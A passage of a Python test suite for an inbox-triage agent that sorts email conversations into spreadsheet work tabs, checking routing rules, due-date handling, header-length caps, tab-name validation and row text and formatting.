    assert (row["When"], row["Due date"]) == ("Waiting 1 day", "")
    assert wt.long_view([far], local=FT_NOW).total == 0, "and on one tab only"
    # No reading is applied to it, whatever it says.
    for when in ("later", "optional", "now", None):
        assert wt.focus_place(far, local=FT_NOW, when=when) == wt.FOCUS_ACT
    # The same two asks from ONE person: that person's own date decides, as it always did.
    own = _only(client, _from(_ft_mail("b", 1, due=40, action="Book the offsite venue."), CLIENT))
    assert wt.focus_place(own, local=FT_NOW) == wt.FOCUS_LONG and wt.focus_of(own, local=FT_NOW) == wt.FOCUS_NONE
    assert wt.tab_due(own, local=FT_NOW) == FT_TODAY + timedelta(days=40)

    # The earliest date of ANY asker decides when it is the more urgent thing.
    near = _only(client, _from(_ft_mail("b", 1, due=2, action="File the reply."), CC))
    assert wt.focus_place(near, local=FT_NOW) == wt.FOCUS_ACT and wt.tab_due(near, local=FT_NOW) == FT_TODAY + timedelta(days=2)
    # Both dated, nobody undated: the earlier date, and Long-term when it is far.
    dated = _only(_from(_ft_mail("a", 2, due=30, action="Renew."), CLIENT),
                  _from(_ft_mail("b", 1, due=50, action="Book."), CC))
    assert wt.focus_place(dated, local=FT_NOW) == wt.FOCUS_LONG
    assert wt.tab_due(dated, local=FT_NOW) == FT_TODAY + timedelta(days=30)
    # An undated ask that has waited past the fortnight does not outrank a date further out.
    old = _only(_from(_ft_mail("a", 20, action="Sign."), CLIENT), _from(_ft_mail("b", 16, due=30, action="Book."), CC))
    assert wt.focus_place(old, local=FT_NOW) == wt.FOCUS_LONG
    # She replied: the undated ask is the other side's move; the date still holds the thread.
    replied = wt.build([client, _from(_ft_mail("b", 1, due=40, action="Book."), CC), _ft_reply("s", 0)],
                       today=FT_TODAY).all_open[0]
    assert wt.focus_place(replied, local=FT_NOW) == wt.FOCUS_LONG
    # Two undated askers: slice one's rule, unchanged — and still no reading applied.
    two = _only(client, _from(_ft_mail("b", 1, action="Fill in the feedback survey."), CC))
    assert wt.focus_place(two, local=FT_NOW, when="optional") == wt.FOCUS_ACT


def test_a_newest_row_triage_could_not_read_is_marked_on_the_process():
    read = _from(_ft_mail("a", 3), CLIENT, summary="Meera asks for the signed copy.")
    unread = _dc.replace(_ft_mail("b", 1, action=None), category=sl_triage.NEEDS_REVIEW, summary="")
    blank = _dc.replace(_ft_mail("b", 1, action=None), summary="")
    assert _only(read).latest_unread is False
    assert _only(read, unread).latest_unread is True and _only(read, blank).latest_unread is True
    assert _only(unread, _dc.replace(read, received_at=read.received_at + timedelta(days=3))).latest_unread is False, \
        "only the NEWEST row decides"


def test_only_the_first_thousand_characters_of_a_from_header_are_ever_parsed():
    """Security L3: the name patterns are quadratic in the header's length and
    run for every thread of every user. 20,000 characters took 3.4 s (plain
    letters) and 6.7 s (brackets) a call before the cap."""
    import time as _time

    assert (wt.FROM_HEADER_MAX_CHARS, wt.FROM_HEADER_HEAD_CHARS + wt.FROM_HEADER_TAIL_CHARS) == (1000, 1000)
    for filler in ("a", "<", "(", "a@", '"', "ab cd "):
        header = (filler * 20_000)[:20_000] + " <riya@acme.example>"
        started = _time.perf_counter()
        name, address = wt.display_name(header), wt.email_address(header)
        assert _time.perf_counter() - started < 0.5, f"{filler!r}: a header must cost milliseconds"
        assert address == "riya@acme.example", "the real address is at the END and is still read"
        assert len(name) <= wt.FROM_HEADER_MAX_CHARS and "@acme" not in name
    # Every ordinary header reads exactly as it did.
    for header, name in (('"Riya Shah" <riya@acme.example>', "Riya Shah"), ("billing@acme.example", "billing"),
                         ("Riya Shah (riya@acme.example) <riya@acme.example>", "Riya Shah"), ("", "")):
        assert wt.display_name(header) == name
    assert wt.sent_by("x" * 5000 + " <Her@Firm.com>", "her@firm.com")


# --------------------------------------------------------------------------- #
# Work tabs (v2, S4) — the tabs she confirmed in Agent Hub: which conversation
# goes to which (one rule, code only), what a tab says, and how it is made.
# --------------------------------------------------------------------------- #

from app.services import firestore_repo as _repo  # noqa: E402
from inbox_triage_agent import work_views as wk  # noqa: E402

WK_NOW = FT_NOW


def _conv(
    thread="w1", *subjects, sender="riya@acme.example", due=None, status=wt.STATUS_WAITING_ON_US,
    action="Send the shortlist.", hours_ago=30, inbound_hours_ago=None,
) -> wt.Process:
    """A conversation for the work-tab rules: ``subjects`` (its title is the
    first), the other side's address, a due date ``due`` days from today."""
    subjects = subjects or ("Paralegal search",)
    latest = WK_NOW - timedelta(hours=hours_ago)
    inbound = WK_NOW - timedelta(hours=hours_ago if inbound_hours_ago is None else inbound_hours_ago)
    return wt.Process(
        thread_id=thread, title=subjects[0], type_label="Reply needed", status=status,
        next_action=action, waiting_days=max(0, hours_ago // 24),
        due=None if due is None else FT_TODAY + timedelta(days=due), mails=2,
        latest_link=sl.message_link("m-" + thread), latest_at=latest, counterpart="Riya Shah",
        subjects=tuple(subjects), counterpart_address=sender, inbound_at=inbound,
    )


def _item(tab_id, name, *, key=None, about="", state="ours", order=0, signals=()) -> wk.Item:
    """A tab as the panel stores it; ``signals`` are ``(kind, value,
    precision)``, copied onto a kept suggestion as S5 copies them."""
    return wk.Item(id=tab_id, name=name, about=about, source="suggested" if key else "own", key=key,
                   state=state, order=order, signals=tuple(
                       {"kind": kind, "value": value, "hit": 0.5, "precision": precision}
                       for kind, value, precision in signals))


def test_the_routing_constants_are_named_and_a_route_of_this_rule_is_one_the_store_takes():
    assert wk.ROUTED_BY_RULE == _repo.ROUTE_BY_RULE, "the store's own word for code routing"
    assert isinstance(wk.ROUTING_VERSION, str) and wk.ROUTING_VERSION
    assert (wk.OWN_WORD_MIN_CHARS, wk.OWN_WORD_PRECISION, wk.WORK_MAX_ROWS) == (4, 0.5, 200)
    entry = {"t": "t_0123abcd", "tv": wk.ROUTING_VERSION, "ts": wk.ROUTED_BY_RULE,
             "seen": WK_NOW.isoformat()}
    assert _repo.inbox_route_problem("thread-1", entry) is None
    assert _repo.inbox_route_problem("thread-1", {**entry, "t": None}) is None, "no tab is a route too"


def test_a_suggested_tab_takes_a_conversation_by_a_verified_keyword_in_any_subject_or_by_the_senders_domain():
    rules = wk.rules_for([
        _item("t_hire", "Hiring", key="k1", signals=[("keyword", "interview", 0.9)]),
        _item("t_bill", "Client billing", key="k2", order=1,
              signals=[("keyword", "invoice", 0.8), ("domain", "acme.co.uk", 0.7)]),
    ])
    assert wk.best_tab(("Interview slots for Friday",), "", rules) == "t_hire"
    assert wk.best_tab(("Re: catch-up", "Invoices for November"), "", rules) == "t_bill", \
        "any subject of the conversation, and the Profiler's own matcher (a plural ending)"
    assert wk.best_tab(("Quick question",), "acme.co.uk", rules) == "t_bill", "the other side's domain"
    assert wk.best_tab(("Quick question",), "other.example", rules) is None, "nothing matched: no work tab"
    assert wk.best_tab(("Interviewer feedback",), "", rules) == "t_hire", \
        "the Profiler's matcher, exactly as it measured the signal"
    # The domain is the registrable domain of the other side's ADDRESS; free
    # mail and her own organisation never equal a signal.
    process = _conv("w1", "Hello", sender="Billing <billing@mail.acme.co.uk>")
    assert wk.route([process], rules, own_domain="firm.com") == {"w1": "t_bill"}
    gmail = _conv("w2", "Hello", sender="someone@gmail.com")
    own = _conv("w3", "Hello", sender="colleague@firm.com")
    assert wk.domain_of(gmail, own_domain="firm.com") == "personal"
    assert wk.domain_of(own, own_domain="firm.com") == "internal"


def test_the_best_score_wins_a_tie_goes_to_the_higher_precision_then_to_the_tab_listed_first():
    def two(a_signals, b_signals, *, flip=False):
        a = _item("t_a", "Renewals", key="a", signals=a_signals)
        b = _item("t_b", "Contracts", key="b", order=1, signals=b_signals)
        if flip:
            a, b = (_dc.replace(b, order=0), _dc.replace(a, order=1))
        return wk.rules_for([a, b] if not flip else [a, b])

    rules = two([("keyword", "contract", 0.6), ("keyword", "renewal", 0.6)], [("keyword", "contract", 0.9)])
    assert wk.best_tab(("Contract renewal for Acme",), "", rules) == "t_a", "1.2 beats 0.9"
    assert wk.best_tab(("Contract for Acme",), "", rules) == "t_b", "0.9 beats 0.6"
    rules = two([("keyword", "contract", 0.4), ("keyword", "renewal", 0.4)], [("keyword", "contract", 0.8)])
    assert wk.best_tab(("Contract renewal",), "", rules) == "t_b", "equal sums: the higher single precision"
    same = [("keyword", "contract", 0.7)]
    assert wk.best_tab(("Contract",), "", two(same, same)) == "t_a", "everything equal: the tab she listed first"
    assert wk.best_tab(("Contract",), "", two(same, same, flip=True)) == "t_b"


def test_a_tab_of_her_own_is_matched_by_the_whole_content_words_of_its_name_and_about():
    assert wk.own_words("Vendor contracts", "Renewals and the paperwork with our vendors") == (
        "vendor", "contracts", "renewals", "paperwork", "vendors")
    assert wk.own_words("Tax", "The new plan for this year") == ("plan", "year"), \
        "fewer than four letters, stop words and the Profiler's generic words are out"
    assert wk.own_words("Important stuff", "Emails and updates") == (), "nothing to match: no rule at all"
    assert wk.rules_for([_item("t_x", "Important stuff", about="Emails and updates")]) == []
    rules = wk.rules_for([_item("t_own", "Board plan", about="Q3 board deck")])
    (rule,) = rules
    assert rule.by_words and rule.words == ("board", "plan", "deck")
    assert wk.best_tab(("Board meeting moved",), "", rules) == "t_own"
    assert wk.best_tab(("Plans for Q3",), "", rules) == "t_own", "a plural ending is allowed"
    assert wk.best_tab(("Planet Fitness offer",), "", rules) is None, "a whole word, nothing longer"
    assert wk.best_tab(("Onboarding checklist",), "", rules) is None, "not inside another word"
    assert wk.best_tab(("Deck",), "", rules) == "t_own"
    assert wk.own_word_pattern("invoice").search("Invoices due") and not wk.own_word_pattern("invoice").search("invoiced")
    assert wk.own_word_pattern("agency").search("Two agencies") and wk.own_word_pattern("agencies").search("one agency")
    assert wk.own_word_pattern("boxes").search("one box") and not wk.own_word_pattern("class").search("clas")


def test_the_routing_matcher_answers_exactly_as_the_per_word_definition_does():
    """Routing asks one compiled :class:`work_views.OwnMatcher` per tab
    (2026-12-11); :func:`work_views.own_word_pattern` stays THE definition.
    Same words found for every subject: case, plural endings, two words one
    spelling serves ("Planes": plan and plane), whole words only, and the
    Unicode case rules (dotless ı, long ſ, Kelvin sign, final ς, ß) the
    per-word patterns follow — plus a seeded sample for breadth."""
    import random

    words = wk.own_words("Plans", "plane class clas boxes agencies kızlar ſtatement naïve straße σοφία invoice "
                                  "KELVIN")
    subjects = ["PLANES and Plan", "Class clas", "one BOX", "Agency", "KIZLAR kizlar", "Statement STATEMENTS",
                "NAÏVE naive", "STRASSE straße", "ΣΟΦΊΑ σοφίας σοφίαs", "invoiced planet", "Kelvin",
                "plan_b plan1 plan-b", "", "Ίσως"]
    rng = random.Random(1211)
    letters = "abcdefghijklmnopqrstuvwxyzıſςσßéK" + "sy" * 4
    for _ in range(300):
        subjects.append(rng.choice([" ", "-", ": ", "_", "/"]).join(
            "".join(ch.upper() if rng.random() < 0.3 else ch for ch in
                    (rng.choice(words) if rng.random() < 0.6 else "".join(rng.choices(letters, k=rng.randint(3, 8)))))
            + rng.choice(["", "s", "es", "ies", "ed"]) for _ in range(rng.randint(1, 6))))
    matcher = wk.own_matcher(words)
    for subject in subjects:
        expected = frozenset(word for word in words if wk.own_word_pattern(word).search(subject))
        assert matcher.matched((subject,)) == expected, subject
    assert matcher.matched(("Planes",)) == {"plans", "plane"}, "one spelling, two of her words: both count"
    assert matcher.matched(("Invoice", "Boxes")) == {"invoice", "boxes"}, "any subject of the conversation"


def test_a_1000_character_description_routes_by_every_word_at_a_cost_that_does_not_grow_with_it(monkeypatch):
    """2026-12-11: her description may be 1,000 characters, and every word of
    it is a routing word — none dropped or capped. Seven such tabs can hold
    ~1,400 distinct words; one cached pattern per word thrashed past its
    1,024 (155 s for 2,000 conversations, measured that day). Routing builds
    one matcher per tab per word list and never asks for a pattern per word."""
    alphabet = "abcdefghijklmnopqrstuvwxyz"

    def word(n: int) -> str:
        return "".join(alphabet[(n // 26 ** k) % 26] for k in range(3)) + "zq"

    items = [_item(f"t_{tab:08x}", f"Tab {alphabet[tab]}xyz", about=" ".join(word(tab * 200 + n) for n in range(200))[:1000],
                   order=tab) for tab in range(7)]
    assert all(len(item.about) == 1000 for item in items)
    rules = wk.rules_for(items)
    assert sum(len(rule.words) for rule in rules) > 1024, "past the old per-word cache"
    last = rules[6].words[-1]
    assert items[6].about.endswith(last), "the last word of the last tab's description is a routing word"
    monkeypatch.setattr(wk, "own_word_pattern", lambda *_: pytest.fail("a pattern per word while routing"))
    wk.own_matcher.cache_clear()
    convs = [_conv(str(n), f"Re: {last.upper()}S, week {n}") for n in range(40)]
    convs += [_conv("x", f"{rules[3].words[0]} and {rules[3].words[-1]} with {rules[5].words[50]}"), _conv("y", "Lunch?")]
    routed = wk.route(convs, rules, own_domain="")
    assert {routed[str(n)] for n in range(40)} == {"t_00000006"} and routed["y"] is None
    assert routed["x"] == "t_00000003", "two of her words (1.0) beat one (0.5), wherever they sit in the text"
    assert wk.own_matcher.cache_info().misses == 7, "one matcher per tab, built once for the whole pass"


def test_her_own_words_weigh_an_even_chance_against_a_measured_signal():
    rules = wk.rules_for([
        _item("t_sug", "Hiring", key="k", signals=[("keyword", "interview", 0.9)]),
        _item("t_own", "Interview scheduling", order=1),
    ])
    assert wk.best_tab(("Interview on Monday",), "", rules) == "t_sug", "0.9 beats one word (0.5)"
    assert wk.best_tab(("Interview scheduling for Monday",), "", rules) == "t_own", "two words (1.0) beat 0.9"


def test_a_kept_suggestion_routes_by_the_signals_on_its_own_item_and_without_any_by_its_words():
    """S5 copies a kept suggestion's verified signals onto the item, so a
    later proposal cannot take them away: the rule never reads the profile."""
    (rule,) = wk.rules_for([_item("t_s", "Lease renewals", key="k", signals=[("keyword", "lease", 0.8)])])
    assert rule.keywords == (("lease", 0.8),) and not rule.by_words
    bare = wk.rules_for([_item("t_s", "Lease renewals", key="vanished", about="Office lease paperwork")])
    (rule,) = bare
    assert rule.by_words and "lease" in rule.words, "a suggestion with no signal: by its name and about"
    assert wk.best_tab(("Lease for the Pune office",), "", bare) == "t_s"
    unreadable = wk.Item(id="t_s", name="Lease renewals", about="", source="suggested", key="k", state="ours",
                         order=0, signals=({"kind": "keyword", "value": "x", "precision": "high"},
                                           {"kind": "domain", "value": "", "precision": 0.5}))
    assert wk.rules_for([unreadable])[0].by_words, "a signal that cannot be read is no signal"
    own_with_signals = _dc.replace(_item("t_o", "Board plan"), signals=({"kind": "keyword", "value": "x", "precision": 1.0},))
    assert wk.rules_for([own_with_signals])[0].by_words, "a tab of her own has no measured signals"
    doc = {"tabs": {"items": [{"id": "t_s", "name": "Leases", "key": "k", "state": "ours",
                               "signals": [{"kind": "keyword", "value": "lease", "precision": 0.8}, "junk"],
                               "open": 3, "your_move": True}]}}
    (item,) = wk.items_of(doc)
    assert item.signals == ({"kind": "keyword", "value": "lease", "precision": 0.8},)
    assert (item.open, item.your_move) == (3, None), "counts read with defaults"


def test_one_conversation_goes_to_at_most_one_tab_and_route_covers_every_conversation():
    rules = wk.rules_for([_item("t_a", "Invoices"), _item("t_b", "Interviews", order=1)])
    convs = [_conv("1", "Invoice 44"), _conv("2", "Interview Friday"), _conv("3", "Lunch?"),
             _conv("4", "Invoice for the interview room")]
    assert wk.route(convs, rules, own_domain="") == {"1": "t_a", "2": "t_b", "3": None, "4": "t_a"}
    assert wk.route(convs, [], own_domain="") == dict.fromkeys(("1", "2", "3", "4"))


def test_the_panel_entries_move_by_id_only_where_the_panel_has_not_moved_them_since():
    """S4 writes ``state`` (+ ``state_at``), ``sheet_id``, ``open``,
    ``your_move`` — and her name only for a rename she made in Sheets — on
    her ``tabs.items[]``, inside S5's transaction. Never on an ``off`` item,
    never her list's version or answers."""
    stored = {"tabs": {"version": 4, "answered_at": "A", "dismissed_at": None, "items": [
        {"id": "t_a", "name": "Hiring", "state": "being_made", "signals": [{"kind": "keyword"}], "about": "x"},
        {"id": "t_b", "name": "Billing", "state": "off", "sheet_id": 712501},
        {"id": "t_c", "name": "Vendors", "state": "being_made"},
        {"id": "t_d", "name": "Leases", "state": "ours", "sheet_id": 712503, "open": 1, "your_move": 1},
    ]}}
    changes = {
        "t_a": wk.ItemChange(state="filling", expect="being_made", sheet_id=712500),
        "t_b": wk.ItemChange(state="deleted", expect="off", sheet_id=None),           # off: never written
        "t_c": wk.ItemChange(state="filling", expect="claimed", sheet_id=712502),     # the panel moved it
        "t_d": wk.ItemChange(open=7, your_move=2, name="Leases (mine)", expect_name="Leases"),
        "t_zz": wk.ItemChange(state="ours", expect="filling"),                        # not in her list
    }
    patch = wk.items_patch(stored, changes, now=WK_NOW)
    assert set(patch) == {"tabs"} and set(patch["tabs"]) == {"items"}, "version and answers are not written"
    a, b, c, d = patch["tabs"]["items"]
    assert a == {"id": "t_a", "name": "Hiring", "state": "filling", "signals": [{"kind": "keyword"}], "about": "x",
                 "sheet_id": 712500, "state_at": WK_NOW.isoformat()}
    assert b == stored["tabs"]["items"][1], "an off item is never written"
    assert c == {"id": "t_c", "name": "Vendors", "state": "being_made", "sheet_id": 712502}, \
        "the state only while it is still the one read; the rest of the change lands"
    assert d == {"id": "t_d", "name": "Leases (mine)", "state": "ours", "sheet_id": 712503, "open": 7, "your_move": 2}
    assert wk.items_patch(stored, {"t_d": wk.ItemChange(name="X", expect_name="Renamed in the panel")}, now=WK_NOW) \
        is None, "her panel rename since stands over a Sheets rename"
    assert wk.items_patch(stored, {"t_c": wk.ItemChange(open=3)}, now=WK_NOW) is None, \
        "no counts on a tab that is not filled"
    assert wk.items_patch(None, changes, now=WK_NOW) is None and wk.items_patch(stored, {}, now=WK_NOW) is None


def test_a_name_she_gives_a_tab_in_sheets_must_pass_the_panels_own_rules_to_become_her_name():
    """S5's rules — ``work_tabs._name_rule`` itself, never a copy that could
    drift from the panel's PUT — then the agent's own tabs, then another of
    her tabs, on or off."""
    from inbox_triage_agent import work_tabs
    assert not hasattr(wk, "name_rule") and not hasattr(wk, "MSG_RESERVED"), "S5's rule and words, not a copy"
    for name in ("H", "x" * 31, "Q3: hiring", "=Hiring", "Hiring (Pune)"):
        assert wk.sheet_name_problem(name, _item("t_q", "Quiet"), []) == work_tabs._name_rule(name)
    item, other = _item("t_a", "Hiring"), _item("t_b", "Client billing", state="off")
    items = [item, other]
    assert wk.sheet_name_problem("Hiring (Pune)", item, items) is None
    assert wk.sheet_name_problem("hiring", item, items) is None, "its own name is no duplicate"
    assert wk.sheet_name_problem("H", item, items) == ("too_short", "Use at least 2 characters.")
    assert wk.sheet_name_problem("x" * 31, item, items) == (
        "too_long", "Keep the name to 30 characters. This one has 31.")
    assert wk.sheet_name_problem("Q3: hiring", item, items) == (
        "bad_character", "A tab name can't use \\ / ? * [ ] or a colon.")
    assert wk.sheet_name_problem("=Hiring", item, items) == (
        "leading_symbol", "Start the name with a letter or a number.")
    assert wk.sheet_name_problem("worktree", item, items) == (
        "reserved", "“worktree” is one of the agent's own tabs. Choose another name.")
    assert wk.sheet_name_problem("Act within 3 days", item, items)[0] == "reserved"
    assert wk.sheet_name_problem("client billing", item, items) == (
        "duplicate", "Two tabs can't share a name. “client billing” is already in this list.")


def test_when_and_next_action_say_how_each_kind_of_row_stands():
    """S7 5.5: a row that waits on THEM says how long since she wrote, and
    what that means for her — never "Waiting N days", never Act's bold
    "Open the email", never an older row's ask. Her rows keep Act's words."""
    late = _conv("late", due=-3)
    soon = _conv("soon", due=1)
    mine = _conv("mine", hours_ago=50)
    theirs = _conv("theirs", status=wt.STATUS_WAITING_ON_THEM, action="", hours_ago=150)
    chase = _conv("chase", status=wt.STATUS_CHASING, action="", hours_ago=30)
    sent_now = _conv("now", status=wt.STATUS_WAITING_ON_THEM, action="", hours_ago=1)
    dated_chase = _conv("dc", status=wt.STATUS_CHASING, action="Send the old form.", due=0, hours_ago=1)
    fyi = _conv("fyi", action="")
    dated_no_action = _conv("dna", due=0, action="")
    rows = (late, soon, mine, theirs, chase, sent_now, dated_chase, fyi, dated_no_action)
    assert [wk.when_text(p, WK_NOW) for p in rows] == [
        "Overdue 3 days", "Tomorrow", "Waiting 2 days", "Sent 6 days ago", "Sent 1 day ago", "Sent today",
        "Sent today", "FYI", "Today"]
    assert (sl.WORK_WHEN_SENT_TODAY, sl.WORK_WHEN_SENT_ONE, sl.WORK_WHEN_SENT_MANY) == (
        "Sent today", "Sent 1 day ago", "Sent {days} days ago")
    due = wt.focus_due
    assert wk.action_text(theirs, None) == sl.WORK_NOTHING_FOR_YOU == "Nothing for you until they reply."
    assert wk.action_text(chase, None) == sl.WORK_CHASE_HINT == "No reply yet. Chase them if you still need an answer."
    assert wk.action_text(dated_chase, due(dated_chase, local=WK_NOW)) == sl.WORK_CHASE_HINT, \
        "a dated row that waits on them: neither Act's 'Open the email' nor an older ask"
    assert wk.action_text(fyi, None) == sl.WORK_ACTION_FYI
    assert wk.action_text(dated_no_action, due(dated_no_action, local=WK_NOW)) == sl.FOCUS_NO_ACTION
    assert wk.action_text(mine, None) == "Send the shortlist."
    overdue_reply = _conv("or", status=wt.STATUS_OVERDUE_REPLY)
    assert [wk.status_text(p, due(p, local=WK_NOW)) for p in (mine, overdue_reply, chase, theirs)] == [
        "Your move", "Overdue reply", "Chasing", "Waiting on them"]
    assert sl.WORK_STATUS_YOUR_MOVE == "Your move"


def test_rows_are_her_move_by_date_then_longest_wait_then_chasing_then_waiting_on_them_then_the_rest():
    """S7 5.5: her move first — dated by date (overdue leads), then undated
    longest wait first; their move after, "Chasing" before "Waiting on
    them", each longest wait first whatever date it carries; the rest last,
    newest first."""
    wot = wt.STATUS_WAITING_ON_THEM
    rows = [
        _conv("fyi-old", action="", hours_ago=90), _conv("theirs-new", status=wot, action="", hours_ago=2),
        _conv("mine-old", hours_ago=80), _conv("soon", due=2), _conv("late-1", due=-1),
        _conv("mine-new", hours_ago=3), _conv("late-5", due=-5), _conv("fyi-new", action="", hours_ago=1),
        _conv("chase-old", status=wt.STATUS_CHASING, action="", hours_ago=100), _conv("today", due=0),
        _conv("theirs-dated", status=wot, action="", due=-1, hours_ago=50),
        _conv("theirs-old", status=wot, action="", hours_ago=120),
        _conv("chase-new", status=wt.STATUS_CHASING, action="", hours_ago=26),
    ]
    built = wk.view(rows, local=WK_NOW)
    assert [p.thread_id for p in built.shown] == [
        "late-5", "late-1", "today", "soon", "mine-old", "mine-new",
        "chase-old", "chase-new", "theirs-old", "theirs-dated", "theirs-new",
        "fyi-new", "fyi-old"]
    assert built.counts() == {"open": 13, "your_move": 6, "new_24h": 3, "overdue": 3}, \
        "need you: her move AND it asks (the two FYI rows do not); new: the newest email she did not send"


def test_a_row_that_would_be_her_move_but_asks_nothing_says_nothing_asked_sits_last_and_does_not_need_her():
    """S7 5.3 item 2, on work tabs: no open action, no usable due date, not
    "Needs review" -> "Overdue reply" or "Your move" becomes "Nothing asked",
    with "FYI" and the quiet sentence, in the asks-nothing tier at the
    bottom, and not one of the "need you". Before this, all six her-move
    rows below were counted ("8 open ... 6 need you"); "Chasing" and
    "Waiting on them" keep their words."""
    q_or = _conv("q-or", "Thank you", status=wt.STATUS_OVERDUE_REPLY, action="", hours_ago=5)
    q_us = _conv("q-us", "Revised layout", action="", hours_ago=2)
    mine = _conv("mine", "Shortlist", hours_ago=50)
    late_reply = _conv("or", "Invoice", status=wt.STATUS_OVERDUE_REPLY, hours_ago=80)     # asks: an action
    dated = _conv("dated", "Court date", action="", due=1)                                  # asks: a due date
    review = _dc.replace(_conv("review", "Unreadable", status=wt.STATUS_OVERDUE_REPLY, action="", hours_ago=70),
                         type_label=sl.CATEGORY_LABELS[sl_triage.NEEDS_REVIEW])                # asks: open it
    theirs = _conv("theirs", "Offer letter", status=wt.STATUS_WAITING_ON_THEM, action="", hours_ago=30)
    chase = _conv("chase", "Form", status=wt.STATUS_CHASING, action="", hours_ago=40)
    built = wk.view([q_or, q_us, mine, late_reply, dated, review, theirs, chase], local=WK_NOW)
    grid = wk.content(built, local=WK_NOW, reading=False, by_words=True, tab="Hiring")
    body = grid[3:3 + len(built.shown)]
    rows = {row[2]: row for row in body}
    assert [row[2] for row in body] == [
        "Court date", "Invoice", "Unreadable", "Shortlist", "Form", "Offer letter", "Revised layout", "Thank you"]
    when, action, status = (sl.WORK_HEADERS.index(name) for name in ("When", "Next action", "Status"))
    asking = ("Court date", "Invoice", "Unreadable", "Shortlist", "Form", "Offer letter")
    assert [rows[t][status] for t in asking] == [
        "Your move", "Overdue reply", "Overdue reply", "Your move", "Chasing", "Waiting on them"]
    for title in ("Revised layout", "Thank you"):
        assert rows[title][status] == sl.STATUS_NOTHING_ASKED == "Nothing asked"
        assert (rows[title][when], rows[title][action]) == (sl.WORK_WHEN_FYI, sl.WORK_ACTION_FYI)
    assert rows["Unreadable"][when].startswith("Waiting ") and rows["Unreadable"][action] == sl.FOCUS_NO_ACTION, \
        "a row the agent could not read asks her to open it"
    assert built.your_move == 4 and grid[0][0] == "8 open conversations in Hiring. 4 need you."
    assert built.counts()["your_move"] == 4, "the panel's count and the record say the same"
    quiet = wk.view([q_or, q_us], local=WK_NOW)
    assert wk.content(quiet, local=WK_NOW, reading=False, by_words=True, tab="Hiring")[0][0] == \
        "2 open conversations in Hiring. None needs you right now."


def test_new_in_24_hours_is_the_newest_email_she_did_not_send():
    assert wt.new_lately(_conv("a", inbound_hours_ago=23), local=WK_NOW)
    assert not wt.new_lately(_conv("b", hours_ago=1, inbound_hours_ago=25), local=WK_NOW), \
        "her own reply an hour ago is not new mail"
    assert not wt.new_lately(_dc.replace(_conv("c"), inbound_at=None), local=WK_NOW)


def test_a_tab_says_how_many_are_open_how_many_wait_on_her_and_what_is_overdue_and_caps_at_two_hundred():
    rows = [_conv(f"t{i:03d}", f"Invoice {i}", hours_ago=i + 1) for i in range(1203)] + [_conv("late", due=-2)]
    built = wk.view(rows, local=WK_NOW)
    grid = wk.content(built, local=WK_NOW, reading=False, by_words=False, tab="Hiring")
    assert grid[0][0] == "1,204 open conversations in Hiring. 1,204 need you. Showing the first 200."
    assert grid[1][0] == (
        "Every open conversation the agent filed under Hiring, with the ones that need you first. "
        "To clear a row, reply, or set its Status to Done or Ignore on the Inbox tab.")
    assert grid[2] == list(sl.WORK_HEADERS)
    assert len(grid) == 3 + 200 + 1 + 2 == wk.LAST_ROW
    assert grid[3][:6] == ["Overdue 2 days", "Send the shortlist.", "Paralegal search", "Riya Shah",
                           "Your move", "Sun 6 Dec"]
    assert grid[3][6] == sl.message_link("m-late")
    assert grid[-2][0] == "1,004 more are not shown. They move up as you clear the rows above."
    assert grid[-1][0] == sl.WORK_PICKED_SUGGESTED
    assert wk.content(built, local=WK_NOW, reading=False, by_words=True, tab="Hiring")[-1][0] == sl.WORK_PICKED_OWN

    def story(*convs):
        return wk.content(wk.view(list(convs), local=WK_NOW), local=WK_NOW, reading=False, by_words=True,
                          tab="Hiring")
    theirs = [_conv(f"w{i}", status=wt.STATUS_WAITING_ON_THEM, action="") for i in range(3)]
    one = story(theirs[0])
    assert one[0][0] == "1 open conversation in Hiring. It does not need you right now."
    assert len(one) == 3 + 1 + 1 + 1, "no over-cap line"
    assert story(_conv("m"))[0][0] == "1 open conversation in Hiring. It needs you."
    assert story(*theirs)[0][0] == "3 open conversations in Hiring. None needs you right now."
    assert story(_conv("m"), *theirs)[0][0] == "4 open conversations in Hiring. 1 needs you."
    assert story(_conv("m"), _conv("n"), *theirs)[0][0] == "5 open conversations in Hiring. 2 need you."
    empty = story()
    assert [row[0] for row in empty] == [
        "No open conversations in Hiring right now.",
        "Conversations the agent files under Hiring appear here within a few minutes.", "When"]
    reading = wk.content(wk.view([], local=WK_NOW), local=WK_NOW, reading=True, by_words=True, tab="Hiring")
    assert reading[0][0] == sl.WORK_STORY_NONE_READING and reading[1][0].startswith(sl.FOCUS_READING_PREFIX)


def test_a_row_that_waits_on_them_is_plain_type_and_only_what_she_must_do_is_bold():
    """S7 5.5: the column is bold for her next action; the two sentences of
    a row that waits on them (and "Nothing is asked of you.") are each one
    run that is NOT bold. A classic run carries no colour; on a Midnight
    sheet each carries its S7 colour (3.4, 5.5): quiet for what asks nothing
    of her, plain ink for the chase hint."""
    rows = [_conv("w", status=wt.STATUS_WAITING_ON_THEM, action="", due=0, hours_ago=2),
            _conv("c", status=wt.STATUS_CHASING, action="", hours_ago=60), _conv("m"),
            _conv("f", action="", hours_ago=1, status=wt.STATUS_WAITING_ON_US)]
    grid = wk.content(wk.view(rows, local=WK_NOW), local=WK_NOW, reading=False, by_words=True, tab="Hiring")
    requests = wk.content_requests(912, grid, stamp="Updated Tue 8 Dec at 12:00 pm (GMT+5:30)")
    sw._views_only(requests, {912})
    sw._raw_only(requests, what="a view")
    cells = [row["values"][1] for row in _rect(requests)["rows"][3:7]]
    assert [cell["userEnteredValue"]["stringValue"] for cell in cells] == [
        "Send the shortlist.", sl.WORK_CHASE_HINT, sl.WORK_NOTHING_FOR_YOU, sl.WORK_ACTION_FYI]
    assert "textFormatRuns" not in cells[0], "her next action keeps the column's bold"
    for cell in cells[1:]:
        assert cell["textFormatRuns"] == [{"startIndex": 0, "format": {"bold": False}}]
    assert sl.FOCUS_NO_ACTION not in str(requests), "never Act's bold 'Open the email' on these rows"
    assert [r["values"][0]["userEnteredValue"]["stringValue"] for r in _rect(requests)["rows"][3:7]] == [
        "Waiting 1 day", "Sent 2 days ago", "Sent today", "FYI"]

    midnight = wk.content_requests(912, grid, stamp="Updated Tue 8 Dec at 12:00 pm (GMT+5:30)", midnight=True)
    sw._views_only(midnight, {912})
    sw._raw_only(midnight, what="a view")
    cells = [row["values"][1] for row in _rect(midnight)["rows"][3:7]]
    assert "textFormatRuns" not in cells[0], "her next action keeps the column's bold ink"
    quiet, ink = style.rgb(style.MUTED_TEXT), style.rgb(style.BODY_TEXT)
    assert [cell["textFormatRuns"] for cell in cells[1:]] == [
